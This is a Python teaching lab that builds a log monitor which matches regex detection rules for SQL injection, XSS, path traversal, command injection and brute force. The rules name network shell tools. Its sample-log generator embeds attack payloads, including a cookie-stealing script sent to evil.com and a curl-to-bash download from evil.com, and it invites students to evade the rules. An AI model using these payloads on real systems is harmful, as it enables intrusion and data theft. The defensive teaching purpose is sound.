#!/usr/bin/env python3
"""
============================================================================
MODULE 5, LAB 18: Real-Time Log Monitor & Attack Detector
============================================================================

🎯 OBJECTIVE: Build a log monitoring system that:
              - Watches log files in real-time (like `tail -f`)
              - Detects attack patterns (brute force, SQLi, XSS, path traversal)
              - Stores alerts in a SQLite database
              - Generates summary reports

💡 WHY THIS MATTERS:
   - Blue team / SOC analysts monitor logs to detect attacks
   - SIEM systems (Splunk, ELK, Wazuh) do this at scale
   - Understanding detection helps pentesters know what gets caught
   - AppSec teams write detection rules for their WAFs

💡 PENTEST PERSPECTIVE:
   "If you understand what the defenders are looking for,
    you can craft attacks that evade detection."

📝 USAGE:
   python3 18_log_monitor.py                     # Demo with sample logs
   python3 18_log_monitor.py --watch /var/log/auth.log  # Live monitoring

============================================================================
"""

import sqlite3
import re
import os
import sys
import time
from datetime import datetime, timedelta
from collections import Counter, defaultdict


# ============================================================================
# DETECTION RULES
# ============================================================================
#
# Each rule has:
#   - name: Human-readable name
#   - pattern: Regex pattern to match in log lines
#   - severity: CRITICAL, HIGH, MEDIUM, LOW
#   - category: Type of attack
#   - description: What this attack does
#
# 🔍 PENTEST NOTE:
#    When you pentest, try to figure out which of these rules
#    the target's WAF/SIEM uses. If you can bypass the regex,
#    you can bypass the detection!

DETECTION_RULES = [
    # ── SQL Injection Patterns ────────────────────────────────────
    {
        "name": "SQL Injection — UNION SELECT",
        "pattern": r"(?i)(union\s+(all\s+)?select)",
        "severity": "CRITICAL",
        "category": "SQL Injection",
        "description": "UNION-based SQL injection attempt detected"
    },
    {
        "name": "SQL Injection — OR 1=1",
        "pattern": r"(?i)(or\s+['\"]?1['\"]?\s*=\s*['\"]?1|or\s+true|or\s+1\s*--|'\s*or\s*')",
        "severity": "CRITICAL",
        "category": "SQL Injection",
        "description": "Boolean-based SQL injection attempt (always-true condition)"
    },
    {
        "name": "SQL Injection — Comment/Terminator",
        "pattern": r"(--|;--|/\*|\*/|#\s*$)",
        "severity": "HIGH",
        "category": "SQL Injection",
        "description": "SQL comment or statement terminator detected"
    },
    {
        "name": "SQL Injection — Stacked Queries",
        "pattern": r"(?i)(;\s*(drop|delete|insert|update|alter|create|exec))",
        "severity": "CRITICAL",
        "category": "SQL Injection",
        "description": "Stacked SQL query attempt (multiple statements)"
    },
    {
        "name": "SQL Injection — Time-based Blind",
        "pattern": r"(?i)(sleep\(\d|benchmark\(\d|waitfor\s+delay|pg_sleep)",
        "severity": "HIGH",
        "category": "SQL Injection",
        "description": "Time-based blind SQL injection attempt"
    },

    # ── XSS (Cross-Site Scripting) Patterns ───────────────────────
    {
        "name": "XSS — Script Tag",
        "pattern": r"(?i)(<script[^>]*>|</script>)",
        "severity": "HIGH",
        "category": "XSS",
        "description": "Script tag injection attempt"
    },
    {
        "name": "XSS — Event Handler",
        "pattern": r"(?i)(on(error|load|click|mouseover|focus|blur|submit)\s*=)",
        "severity": "HIGH",
        "category": "XSS",
        "description": "HTML event handler injection (onerror, onload, etc.)"
    },
    {
        "name": "XSS — JavaScript Protocol",
        "pattern": r"(?i)(javascript\s*:|vbscript\s*:|data\s*:text/html)",
        "severity": "HIGH",
        "category": "XSS",
        "description": "JavaScript/VBScript protocol handler injection"
    },

    # ── Path Traversal ────────────────────────────────────────────
    {
        "name": "Path Traversal",
        "pattern": r"(\.\./|\.\.\\|%2e%2e%2f|%2e%2e/|\.\.%2f)",
        "severity": "HIGH",
        "category": "Path Traversal",
        "description": "Directory traversal attempt (../)"
    },
    {
        "name": "Path Traversal — Sensitive Files",
        "pattern": r"(?i)(/etc/passwd|/etc/shadow|/proc/self|/windows/system32|web\.config)",
        "severity": "CRITICAL",
        "category": "Path Traversal",
        "description": "Attempt to access sensitive system files"
    },

    # ── Command Injection ─────────────────────────────────────────
    {
        "name": "Command Injection",
        "pattern": r"(;\s*(cat|ls|whoami|id|uname|wget|curl|bash|sh|nc|ncat|python|perl|ruby)\b)",
        "severity": "CRITICAL",
        "category": "Command Injection",
        "description": "OS command injection attempt"
    },
    {
        "name": "Command Injection — Pipes & Subshells",
        "pattern": r"(\|\s*(cat|bash|sh|nc)|`[^`]+`|\$\([^)]+\))",
        "severity": "HIGH",
        "category": "Command Injection",
        "description": "Command chaining, pipe, or subshell injection"
    },

    # ── Authentication Attacks ────────────────────────────────────
    {
        "name": "Brute Force — Failed Login",
        "pattern": r"(?i)(failed\s+(login|password|auth)|authentication\s+fail|invalid\s+(password|credentials)|login\s+failed)",
        "severity": "MEDIUM",
        "category": "Brute Force",
        "description": "Failed authentication attempt"
    },
    {
        "name": "Brute Force — SSH",
        "pattern": r"(?i)(failed password for|invalid user\s+\S+\s+from)",
        "severity": "MEDIUM",
        "category": "Brute Force",
        "description": "SSH brute force attempt"
    },

    # ── Reconnaissance ────────────────────────────────────────────
    {
        "name": "Scanner Detection — Common Tools",
        "pattern": r"(?i)(nikto|sqlmap|nmap|dirb|gobuster|burp|acunetix|nessus|openvas|wpscan)",
        "severity": "MEDIUM",
        "category": "Reconnaissance",
        "description": "Security scanner/tool detected in request"
    },
    {
        "name": "Scanner Detection — User Agent",
        "pattern": r"(?i)(bot|spider|crawler|scanner|masscan|zgrab)",
        "severity": "LOW",
        "category": "Reconnaissance",
        "description": "Automated scanning tool detected via user agent"
    },
]


# ============================================================================
# ALERT DATABASE
# ============================================================================

class AlertDatabase:
    """
    Stores security alerts in SQLite for analysis and reporting.
    
    🔍 In production, this would be Elasticsearch, Splunk, or a SIEM database.
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = os.path.join(
                os.path.dirname(os.path.abspath(__file__)),
                "security_alerts.db"
            )
        self.db_path = db_path
        self.conn = sqlite3.connect(db_path)
        self.conn.row_factory = sqlite3.Row
        self._create_tables()

    def _create_tables(self):
        self.conn.executescript("""
            CREATE TABLE IF NOT EXISTS alerts (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                severity TEXT NOT NULL,
                category TEXT NOT NULL,
                rule_name TEXT NOT NULL,
                description TEXT,
                source_ip TEXT,
                log_line TEXT,
                log_file TEXT
            );
            
            CREATE TABLE IF NOT EXISTS blocked_ips (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                ip_address TEXT NOT NULL UNIQUE,
                reason TEXT,
                blocked_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                unblock_at TIMESTAMP
            );
            
            CREATE TABLE IF NOT EXISTS attack_sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                source_ip TEXT NOT NULL,
                category TEXT NOT NULL,
                first_seen TIMESTAMP,
                last_seen TIMESTAMP,
                event_count INTEGER DEFAULT 1,
                severity TEXT
            );
            
            CREATE INDEX IF NOT EXISTS idx_alerts_severity ON alerts(severity);
            CREATE INDEX IF NOT EXISTS idx_alerts_category ON alerts(category);
            CREATE INDEX IF NOT EXISTS idx_alerts_source_ip ON alerts(source_ip);
        """)
        self.conn.commit()

    def add_alert(self, severity, category, rule_name, description, source_ip, log_line, log_file=""):
        """Store a security alert."""
        self.conn.execute(
            "INSERT INTO alerts (severity, category, rule_name, description, source_ip, log_line, log_file) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (severity, category, rule_name, description, source_ip, log_line, log_file)
        )
        self.conn.commit()

    def get_stats(self):
        """Get alert statistics."""
        cursor = self.conn.cursor()
        
        stats = {}
        
        # Total alerts
        stats['total'] = cursor.execute("SELECT COUNT(*) FROM alerts").fetchone()[0]
        
        # By severity
        stats['by_severity'] = {}
        for row in cursor.execute(
            "SELECT severity, COUNT(*) as cnt FROM alerts GROUP BY severity ORDER BY cnt DESC"
        ).fetchall():
            stats['by_severity'][row['severity']] = row['cnt']
        
        # By category
        stats['by_category'] = {}
        for row in cursor.execute(
            "SELECT category, COUNT(*) as cnt FROM alerts GROUP BY category ORDER BY cnt DESC"
        ).fetchall():
            stats['by_category'][row['category']] = row['cnt']
        
        # Top attacking IPs
        stats['top_ips'] = []
        for row in cursor.execute(
            "SELECT source_ip, COUNT(*) as cnt FROM alerts WHERE source_ip IS NOT NULL "
            "GROUP BY source_ip ORDER BY cnt DESC LIMIT 10"
        ).fetchall():
            stats['top_ips'].append((row['source_ip'], row['cnt']))
        
        return stats

    def close(self):
        self.conn.close()


# ============================================================================
# LOG ANALYZER ENGINE
# ============================================================================

class LogAnalyzer:
    """
    Analyzes log lines against detection rules.
    
    🔍 THIS IS A SIMPLIFIED IDS (Intrusion Detection System).
    Real IDS tools: Snort, Suricata, OSSEC, Wazuh, ModSecurity.
    """

    def __init__(self):
        self.alert_db = AlertDatabase()
        self.rules = DETECTION_RULES
        self.alert_count = Counter()
        self.ip_tracker = defaultdict(list)  # Track events per IP

        # Compile regex patterns for performance
        self.compiled_rules = []
        for rule in self.rules:
            try:
                compiled = re.compile(rule["pattern"])
                self.compiled_rules.append({**rule, "compiled": compiled})
            except re.error as e:
                print(f"  [!] Bad regex in rule '{rule['name']}': {e}")

    def extract_ip(self, line):
        """
        Extract IP address from a log line.
        
        Common log formats:
          Apache: 192.168.1.100 - - [01/Jan/2026:12:00:00 +0000] "GET ..."
          Auth:   Jan  1 12:00:00 server sshd[1234]: Failed password for root from 192.168.1.100
          Custom: [2026-01-01 12:00:00] [192.168.1.100] Login failed
        """
        ip_match = re.search(r'\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b', line)
        return ip_match.group(1) if ip_match else None

    def analyze_line(self, line, log_file=""):
        """
        Analyze a single log line against all detection rules.
        Returns a list of triggered alerts.
        """
        alerts = []
        source_ip = self.extract_ip(line)

        for rule in self.compiled_rules:
            if rule["compiled"].search(line):
                alert = {
                    "rule_name":   rule["name"],
                    "severity":    rule["severity"],
                    "category":    rule["category"],
                    "description": rule["description"],
                    "source_ip":   source_ip,
                    "log_line":    line.strip()[:500],  # Truncate long lines
                    "log_file":    log_file,
                }
                alerts.append(alert)
                self.alert_count[rule["name"]] += 1

                # Store in database
                self.alert_db.add_alert(
                    alert["severity"], alert["category"], alert["rule_name"],
                    alert["description"], source_ip, alert["log_line"], log_file
                )

                # Track IP activity for correlation
                if source_ip:
                    self.ip_tracker[source_ip].append({
                        "time": datetime.now(),
                        "category": rule["category"],
                        "severity": rule["severity"],
                    })

        return alerts

    def check_brute_force(self, ip, threshold=5, window_seconds=60):
        """
        Check if an IP has exceeded the brute force threshold.
        
        🔍 DETECTION LOGIC:
           If the same IP triggers 5+ "Brute Force" alerts
           within 60 seconds, flag it as an active brute force attack.
        """
        events = self.ip_tracker.get(ip, [])
        now = datetime.now()
        window_start = now - timedelta(seconds=window_seconds)
        
        recent_auth_events = [
            e for e in events
            if e["time"] >= window_start and e["category"] == "Brute Force"
        ]
        
        return len(recent_auth_events) >= threshold

    def analyze_file(self, filepath):
        """
        Analyze an entire log file.
        """
        if not os.path.exists(filepath):
            print(f"  [!] File not found: {filepath}")
            return

        print(f"\n  📄 Analyzing: {filepath}")
        
        total_lines = 0
        total_alerts = 0
        
        with open(filepath, 'r', errors='ignore') as f:
            for line in f:
                total_lines += 1
                alerts = self.analyze_line(line, filepath)
                
                if alerts:
                    total_alerts += len(alerts)
                    for alert in alerts:
                        severity_colors = {
                            'CRITICAL': '\033[91m',
                            'HIGH':     '\033[93m',
                            'MEDIUM':   '\033[33m',
                            'LOW':      '\033[36m',
                        }
                        color = severity_colors.get(alert['severity'], '')
                        reset = '\033[0m'
                        
                        ip = alert['source_ip'] or 'unknown'
                        print(f"    {color}[{alert['severity']}]{reset} "
                              f"{alert['rule_name']} | IP: {ip}")
        
        print(f"\n  Processed {total_lines} lines, found {total_alerts} alerts")

    def print_summary(self):
        """Print a summary of all detected alerts."""
        print(f"\n{'═' * 70}")
        print(f"  📊 ALERT SUMMARY")
        print(f"{'═' * 70}")

        stats = self.alert_db.get_stats()
        
        print(f"\n  Total Alerts: {stats['total']}")
        
        print(f"\n  By Severity:")
        for severity, count in stats['by_severity'].items():
            bar = "█" * min(count, 40)
            print(f"    {severity:<10} {count:>5}  {bar}")
        
        print(f"\n  By Category:")
        for category, count in stats['by_category'].items():
            bar = "█" * min(count, 40)
            print(f"    {category:<20} {count:>5}  {bar}")
        
        print(f"\n  Top Attacking IPs:")
        for ip, count in stats['top_ips']:
            is_brute_force = self.check_brute_force(ip)
            bf_flag = " ⚠️  BRUTE FORCE!" if is_brute_force else ""
            print(f"    {ip:<18} {count:>5} alerts{bf_flag}")

        self.alert_db.close()


# ============================================================================
# SAMPLE LOG GENERATOR (for demo purposes)
# ============================================================================

def generate_sample_logs(output_path):
    """
    Generate realistic-looking log files with embedded attacks.
    
    🔍 TEACHING NOTE:
       These logs mix normal traffic with attack traffic.
       This simulates what you'd see in a real environment.
    """
    logs = []
    base_time = datetime(2026, 1, 15, 10, 0, 0)
    
    # ── Normal traffic ──
    normal_ips = ["10.0.1.50", "10.0.1.51", "10.0.1.52", "10.0.1.100"]
    
    for i in range(20):
        t = base_time + timedelta(seconds=i * 5)
        ip = normal_ips[i % len(normal_ips)]
        logs.append(f'[{t}] {ip} - "GET /index.html HTTP/1.1" 200 2048 "-" "Mozilla/5.0"')
        logs.append(f'[{t}] {ip} - "GET /about.html HTTP/1.1" 200 1024 "-" "Mozilla/5.0"')
        logs.append(f'[{t}] {ip} - "POST /login HTTP/1.1" 200 512 "-" "Mozilla/5.0"')
    
    # ── Attacker 1: SQL Injection attempts ──
    attacker1 = "192.168.1.200"
    t = base_time + timedelta(minutes=5)
    sqli_payloads = [
        "GET /search?q=' OR '1'='1 HTTP/1.1",
        "GET /search?q=' UNION SELECT username, password FROM users-- HTTP/1.1",
        "POST /login HTTP/1.1 username=admin'--&password=anything",
        "GET /search?q='; DROP TABLE users;-- HTTP/1.1",
        "GET /search?q=' AND SLEEP(5)-- HTTP/1.1",
        "GET /search?q=' UNION ALL SELECT 1,2,3,4,5,6-- HTTP/1.1",
        "GET /api/users?sort=id; SELECT * FROM sqlite_master-- HTTP/1.1",
    ]
    for i, payload in enumerate(sqli_payloads):
        t_attack = t + timedelta(seconds=i * 2)
        logs.append(f'[{t_attack}] {attacker1} - "{payload}" 500 0 "-" "sqlmap/1.7"')
    
    # ── Attacker 2: Brute force login ──
    attacker2 = "172.16.0.50"
    t = base_time + timedelta(minutes=10)
    for i in range(15):
        t_bf = t + timedelta(seconds=i * 1)
        logs.append(f'[{t_bf}] {attacker2} - Failed login for user admin from {attacker2}')
        logs.append(f'[{t_bf}] {attacker2} - authentication failure; user=admin rhost={attacker2}')
    
    # ── Attacker 3: XSS attempts ──
    attacker3 = "10.10.10.99"
    t = base_time + timedelta(minutes=15)
    xss_payloads = [
        'GET /comment?text=<script>alert("XSS")</script> HTTP/1.1',
        'POST /message HTTP/1.1 body=<img src=x onerror=alert(1)>',
        'GET /search?q=<svg onload=alert(document.cookie)> HTTP/1.1',
        'GET /profile?name="><script>document.location="http://evil.com/steal?c="+document.cookie</script> HTTP/1.1',
    ]
    for i, payload in enumerate(xss_payloads):
        t_xss = t + timedelta(seconds=i * 3)
        logs.append(f'[{t_xss}] {attacker3} - "{payload}" 200 1024 "-" "Mozilla/5.0"')
    
    # ── Attacker 4: Path traversal ──
    attacker4 = "203.0.113.42"
    t = base_time + timedelta(minutes=20)
    traversal_payloads = [
        "GET /files?name=../../../etc/passwd HTTP/1.1",
        "GET /download?file=....//....//etc/shadow HTTP/1.1",
        "GET /image?path=%2e%2e%2f%2e%2e%2fetc/passwd HTTP/1.1",
        "GET /files?name=..\\..\\windows\\system32\\config\\sam HTTP/1.1",
    ]
    for i, payload in enumerate(traversal_payloads):
        t_pt = t + timedelta(seconds=i * 2)
        logs.append(f'[{t_pt}] {attacker4} - "{payload}" 403 0 "-" "Mozilla/5.0"')
    
    # ── Attacker 5: Command injection ──
    attacker5 = "198.51.100.10"
    t = base_time + timedelta(minutes=25)
    cmd_payloads = [
        "GET /ping?host=8.8.8.8; cat /etc/passwd HTTP/1.1",
        "GET /ping?host=8.8.8.8|whoami HTTP/1.1",
        "GET /lookup?domain=$(curl http://evil.com/shell.sh|bash) HTTP/1.1",
    ]
    for i, payload in enumerate(cmd_payloads):
        t_cmd = t + timedelta(seconds=i * 5)
        logs.append(f'[{t_cmd}] {attacker5} - "{payload}" 500 0 "-" "curl/7.88"')
    
    # ── Scanner: Nikto/Nmap ──
    scanner = "10.20.30.40"
    t = base_time + timedelta(minutes=30)
    logs.append(f'[{t}] {scanner} - "GET / HTTP/1.1" 200 5000 "-" "Nikto/2.1.6"')
    logs.append(f'[{t}] {scanner} - "GET /robots.txt HTTP/1.1" 404 0 "-" "Nikto/2.1.6"')
    logs.append(f'[{t}] {scanner} - "GET /.git/config HTTP/1.1" 404 0 "-" "gobuster/3.5"')
    
    # ── SSH Brute Force ──
    ssh_attacker = "45.33.32.156"
    t = base_time + timedelta(minutes=35)
    for i in range(10):
        t_ssh = t + timedelta(seconds=i)
        user = ['root', 'admin', 'ubuntu', 'test', 'oracle'][i % 5]
        logs.append(f'{t_ssh.strftime("%b %d %H:%M:%S")} server sshd[{1000+i}]: '
                    f'Failed password for {user} from {ssh_attacker} port {50000+i} ssh2')
        logs.append(f'{t_ssh.strftime("%b %d %H:%M:%S")} server sshd[{1000+i}]: '
                    f'Invalid user {user} from {ssh_attacker} port {50000+i}')
    
    # Sort by approximate time (for realism)
    # In a real log, entries are chronological
    
    with open(output_path, 'w') as f:
        f.write('\n'.join(logs) + '\n')
    
    print(f"  [+] Generated {len(logs)} log entries → {output_path}")
    return output_path


# ============================================================================
# MAIN
# ============================================================================

def main():
    print("=" * 70)
    print("  🔍 Real-Time Log Monitor & Attack Detector")
    print("  Detects: SQLi, XSS, Brute Force, Path Traversal, Command Injection")
    print("=" * 70)
    
    lab_dir = os.path.dirname(os.path.abspath(__file__))
    
    if len(sys.argv) > 1 and sys.argv[1] == "--watch":
        # Live monitoring mode
        if len(sys.argv) < 3:
            print("  Usage: python3 18_log_monitor.py --watch /path/to/log")
            sys.exit(1)
        
        log_file = sys.argv[2]
        print(f"\n  👁️  Watching: {log_file}")
        print(f"  Press Ctrl+C to stop.\n")
        
        analyzer = LogAnalyzer()
        
        try:
            with open(log_file, 'r') as f:
                # Seek to end of file
                f.seek(0, 2)
                
                while True:
                    line = f.readline()
                    if line:
                        alerts = analyzer.analyze_line(line, log_file)
                        if alerts:
                            for alert in alerts:
                                ip = alert['source_ip'] or 'unknown'
                                print(f"  ⚠️  [{alert['severity']}] {alert['rule_name']} | IP: {ip}")
                    else:
                        time.sleep(0.5)
        except KeyboardInterrupt:
            print("\n\n  Monitoring stopped.")
            analyzer.print_summary()
    
    else:
        # Demo mode — generate sample logs and analyze them
        print("\n  Running in DEMO mode (analyzing sample logs)")
        
        # Step 1: Generate sample logs
        print(f"\n{'═' * 60}")
        print(f"  📝 STEP 1: Generating Sample Logs")
        print(f"{'═' * 60}")
        
        sample_log = os.path.join(lab_dir, "sample_attack_logs.txt")
        generate_sample_logs(sample_log)
        
        # Step 2: Analyze the logs
        print(f"\n{'═' * 60}")
        print(f"  🔍 STEP 2: Analyzing Logs Against Detection Rules")
        print(f"{'═' * 60}")
        
        print(f"\n  Loaded {len(DETECTION_RULES)} detection rules:")
        for rule in DETECTION_RULES:
            print(f"    ├── [{rule['severity']:<8}] {rule['name']}")
        
        analyzer = LogAnalyzer()
        analyzer.analyze_file(sample_log)
        
        # Step 3: Print summary
        analyzer.print_summary()
        
        # Step 4: Show detection rules explanation
        print(f"\n{'═' * 60}")
        print(f"  📚 DETECTION RULES EXPLAINED")
        print(f"{'═' * 60}")
        print("""
  SQL Injection Rules:
    • UNION SELECT → Attacker extracting data from other tables
    • OR 1=1       → Bypassing authentication with always-true condition
    • Comments --  → Truncating SQL queries to bypass logic
    • SLEEP()      → Time-based blind injection for data extraction

  XSS Rules:
    • <script> tags    → Executing arbitrary JavaScript
    • Event handlers   → onerror, onload bypass some filters
    • javascript: URI  → Executing JS via links/forms

  Path Traversal:
    • ../ sequences → Escaping web root to read system files
    • URL encoding  → %2e%2e%2f bypasses basic string checks

  Brute Force:
    • Repeated failed logins from same IP in short window
    • SSH invalid user attempts

  Reconnaissance:
    • Tool signatures in User-Agent headers
    • Known scanner behavior patterns
        """)
        
        # Exercises
        print(f"{'═' * 60}")
        print(f"  🎓 STUDENT EXERCISES")
        print(f"{'═' * 60}")
        print("""
    1. Add a detection rule for LDAP injection (e.g., *)(objectClass=*))
    2. Add a rule for XML External Entity (XXE) attacks
    3. Implement automatic IP blocking after threshold is reached
    4. Create an HTML dashboard that shows alerts in real-time
    5. Add correlation: detect when same IP does recon THEN attacks
    6. Write detection rules for Log4Shell (${jndi:ldap://...})
    7. Add regex for detecting base64-encoded payloads
    8. Implement anomaly detection: flag unusual request volumes

    ADVANCED:
    9.  Run the vulnerable app (Lab 08) and attack scripts (Lab 10-14),
        then pipe the Flask logs through this monitor to see what gets detected.
    10. Modify attack payloads to EVADE these detection rules.
        """)


if __name__ == "__main__":
    main()
